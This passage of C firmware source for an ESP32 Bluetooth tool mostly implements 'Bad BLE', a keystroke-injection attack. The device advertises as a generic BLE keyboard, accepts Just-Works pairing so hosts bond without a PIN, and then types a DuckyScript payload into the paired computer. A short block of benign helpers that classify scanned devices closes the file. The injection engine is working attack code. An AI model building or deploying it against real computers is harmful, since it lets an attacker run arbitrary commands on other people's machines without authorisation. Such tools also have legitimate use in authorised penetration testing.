                if (ascii_to_hid(*t, &m, &k)) { hid_tap(m, k); s_badble_keys++; }
            }
            if (default_delay) badble_delay(default_delay);
            continue;
        }
        /* otherwise: a key / modifier combo line */
        uint8_t mod = 0, key = 0;
        char *save = nullptr;
        for (char *tok = strtok_r(s, " ", &save); tok; tok = strtok_r(nullptr, " ", &save)) {
            uint8_t m = 0, k = 0;
            if (ducky_key(tok, &m, &k)) { mod |= m; if (k) key = k; }
        }
        hid_tap(mod, key);
        s_badble_keys++;
        if (default_delay) badble_delay(default_delay);
    }

    if (s_badble) s_badble_state = BADBLE_DONE;
    s_badble_task = nullptr;
    vTaskDelete(nullptr);
}

static int badble_gap_event(struct ble_gap_event *event, void *);

static void badble_advertise(void)
{
    struct ble_hs_adv_fields f = {};
    f.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
    f.name = (uint8_t *)s_badble_name;
    f.name_len = strlen(s_badble_name);
    f.name_is_complete = 1;
    f.appearance = 0x03C1; /* HID keyboard */
    f.appearance_is_present = 1;
    f.uuids16 = &UUID_HID_SVC;
    f.num_uuids16 = 1;
    f.uuids16_is_complete = 1;
    if (ble_gap_adv_set_fields(&f) != 0) {
        struct ble_hs_adv_fields f2 = {};
        f2.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
        f2.name = (uint8_t *)s_badble_name;
        f2.name_len = strlen(s_badble_name);
        f2.name_is_complete = 1;
        ble_gap_adv_set_fields(&f2);
    }
    struct ble_gap_adv_params adv = {};
    adv.conn_mode = BLE_GAP_CONN_MODE_UND;
    adv.disc_mode = BLE_GAP_DISC_MODE_GEN;
    ble_gap_adv_start(s_own_addr_type, nullptr, BLE_HS_FOREVER, &adv, badble_gap_event, nullptr);
}

static int badble_gap_event(struct ble_gap_event *event, void *)
{
    switch (event->type) {
    case BLE_GAP_EVENT_CONNECT:
        if (event->connect.status == 0) {
            s_badble_conn = event->connect.conn_handle;
            s_badble_state = BADBLE_CONNECTED;
            ble_gap_security_initiate(s_badble_conn); /* prompt the host to pair */
        } else if (s_badble) {
            badble_advertise();
        }
        break;
    case BLE_GAP_EVENT_DISCONNECT:
        s_badble_notify = false;
        s_badble_conn = 0xFFFF;
        if (s_badble && s_badble_state != BADBLE_DONE) {
            s_badble_state = BADBLE_ADVERTISING;
            badble_advertise();
        }
        break;
    case BLE_GAP_EVENT_ADV_COMPLETE:
        if (s_badble) badble_advertise();
        break;
    case BLE_GAP_EVENT_SUBSCRIBE:
        if (event->subscribe.attr_handle == s_hid_report_handle)
            s_badble_notify = event->subscribe.cur_notify;
        break;
    case BLE_GAP_EVENT_REPEAT_PAIRING: {
        struct ble_gap_conn_desc desc;
        if (ble_gap_conn_find(event->repeat_pairing.conn_handle, &desc) == 0)
            ble_store_util_delete_peer(&desc.peer_id_addr);
        return BLE_GAP_REPEAT_PAIRING_RETRY;
    }
    default:
        break;
    }
    return 0;
}

const char *bt_badble_state_str(int state)
{
    switch (state) {
    case BADBLE_ADVERTISING: return "advertising";
    case BADBLE_CONNECTED: return "paired, waiting";
    case BADBLE_RUNNING: return "typing";
    case BADBLE_DONE: return "done";
    default: return "idle";
    }
}

bool bt_badble_start(const char *ducky, const char *adv_name)
{
    if (!s_ready || s_badble) return false;
    if (s_scanning) bt_scan_stop();
    if (s_periph) bt_peripheral_stop();
    if (s_broadcast) bt_broadcast_stop();
    if (s_spam) bt_spam_stop();
    if (ble_gap_adv_active()) ble_gap_adv_stop();

    strlcpy(s_badble_name, (adv_name && *adv_name) ? adv_name : "BLE Keyboard", sizeof(s_badble_name));
    strlcpy(s_badble_script, ducky ? ducky : "", sizeof(s_badble_script));

    /* estimate payload size for progress (STRING chars + one per combo/enter line) */
    s_badble_total = 0;
    for (const char *q = s_badble_script; *q;) {
        char ln[256];
        int n = 0;
        while (*q && *q != '\n' && n < (int)sizeof(ln) - 1) { if (*q != '\r') ln[n++] = *q; q++; }
        if (*q == '\n') q++;
        ln[n] = 0;
        char *s = ln;
        while (*s == ' ' || *s == '\t') s++;
        if (!*s || !strncasecmp(s, "REM", 3) || !strncasecmp(s, "DELAY", 5) ||
            !strncasecmp(s, "DEFAULT", 7)) continue;
        if (!strncasecmp(s, "STRING", 6)) s_badble_total += strlen(s + skip_token(s));
        else s_badble_total += 1;
    }

    s_badble_keys = 0;
    s_badble_notify = false;
    s_badble_conn = 0xFFFF;
    s_badble_state = BADBLE_ADVERTISING;
    s_badble = true;
    badble_advertise();
    if (xTaskCreatePinnedToCore(badble_task, "badble", 4096, nullptr, 4, &s_badble_task, 0) != pdPASS) {
        s_badble = false;
        if (ble_gap_adv_active()) ble_gap_adv_stop();
        return false;
    }
    ESP_LOGW(TAG, "Bad BLE advertising as '%s' (%lu keys)", s_badble_name, (unsigned long)s_badble_total);
    return true;
}

void bt_badble_stop(void)
{
    if (!s_badble) return;
    s_badble = false;
    while (s_badble_task) vTaskDelay(pdMS_TO_TICKS(10));
    if (s_badble_conn != 0xFFFF) ble_gap_terminate(s_badble_conn, BLE_ERR_REM_USER_CONN_TERM);
    if (ble_gap_adv_active()) ble_gap_adv_stop();
    s_badble_conn = 0xFFFF;
    s_badble_notify = false;
    s_badble_state = BADBLE_IDLE;
}

bool bt_badble_running(void) { return s_badble; }

void bt_badble_status(badble_status_t *out)
{
    memset(out, 0, sizeof(*out));
    out->active = s_badble;
    out->state = s_badble_state;
    out->notify_ready = s_badble_notify;
    out->keys_sent = s_badble_keys;
    out->total_keys = s_badble_total;
    strlcpy(out->adv_name, s_badble_name, sizeof(out->adv_name));
}

/* ---------------- host bring-up ---------------- */

static void on_sync(void)
{
    ble_hs_util_ensure_addr(0);
    ble_hs_id_infer_auto(0, &s_own_addr_type);
    s_ready = true;
    ESP_LOGI(TAG, "BLE ready");
}

static void on_reset(int reason)
{
    s_ready = false;
    ESP_LOGW(TAG, "BLE reset, reason %d", reason);
}

static void host_task(void *)
{
    nimble_port_run();
    nimble_port_freertos_deinit();
}

void bt_init(void)
{
    s_lock = xSemaphoreCreateRecursiveMutex();
    if (nimble_port_init() != ESP_OK) {
        ESP_LOGE(TAG, "nimble_port_init failed");
        return;
    }
    ble_hs_cfg.sync_cb = on_sync;
    ble_hs_cfg.reset_cb = on_reset;
    ble_hs_cfg.store_status_cb = ble_store_util_status_rr;
    /* Just-Works bonding so BLE-HID hosts will accept the keyboard (Bad BLE). */
    ble_hs_cfg.sm_io_cap = BLE_HS_IO_NO_INPUT_OUTPUT;
    ble_hs_cfg.sm_bonding = 1;
    ble_hs_cfg.sm_sc = 1;
    ble_hs_cfg.sm_our_key_dist = BLE_SM_PAIR_KEY_DIST_ENC | BLE_SM_PAIR_KEY_DIST_ID;
    ble_hs_cfg.sm_their_key_dist = BLE_SM_PAIR_KEY_DIST_ENC | BLE_SM_PAIR_KEY_DIST_ID;

    ble_svc_gap_init();
    ble_svc_gatt_init();
    gatt_build();
    ble_gatts_count_cfg(s_svcs);
    ble_gatts_add_svcs(s_svcs);
    badble_gatt_build();
    ble_gatts_count_cfg(s_hid_svcs);
    ble_gatts_add_svcs(s_hid_svcs);
    ble_svc_gap_device_name_set(s_name);
    /* NimBLE's store/config package self-initializes via sysinit; its RAM-backed
       key store is enough for the Just-Works bonds Bad BLE needs. */

    nimble_port_freertos_init(host_task);
}

bool bt_ready(void) { return s_ready; }

/* ---------------- helpers ---------------- */

const char *bt_company_name(uint16_t id)
{
    switch (id) {
    case 0x0006: return "Microsoft";
    case 0x004C: return "Apple";
    case 0x0075: return "Samsung";
    case 0x00E0: return "Google";
    case 0x0059: return "Nordic";
    case 0x0499: return "Ruuvi";
    case 0x0157: return "Huawei";
    case 0x038F: return "Xiaomi";
    case 0x02E5: return "Espressif";
    case 0x0171: return "Amazon";
    case 0x0087: return "Garmin";
    case 0x00D2: return "Fitbit";
    case 0x0001: return "Ericsson";
    case 0x000F: return "Broadcom";
    case 0xFFFF: return "";
    default: return "";
    }
}

const char *bt_appearance_name(uint16_t a)
{
    switch (a >> 6) { /* category = top 10 bits */
    case 1: return "Phone";
    case 2: return "Computer";
    case 3: return "Watch";
    case 5: return "Display";
    case 7: return "Tag";
    case 8: return "Keyring";
    case 9: return "Media player";
    case 10: return "Barcode";
    case 64: return "Wearable";
    case 66: return "Sensor";
    case 81: return "Heart rate";
    case 0x21: return "Headset";
    case 0x22: return "Headphones";
    case 0x23: return "Speaker";
    default: return a ? "Device" : "";
    }
}

const char *bt_classify(const bt_dev_t *d)
{
    const char *ap = bt_appearance_name(d->appearance);
    if (ap[0]) return ap;
    for (int i = 0; i < d->n_svc16; i++) {
        switch (d->svc16[i]) {
        case 0x180D: return "Heart rate";
        case 0x180F: return "Battery";
        case 0x1812: return "HID input";
        case 0xFE9F: return "Google";
        case 0xFD6F: return "Exposure tag";
        case 0xFEAA: return "Eddystone";
        }
    }
    if (d->company == 0x004C) return "Apple device";
    if (d->company == 0x0006) return "Microsoft";
    if (!d->connectable) return "Beacon";
    return "";
}
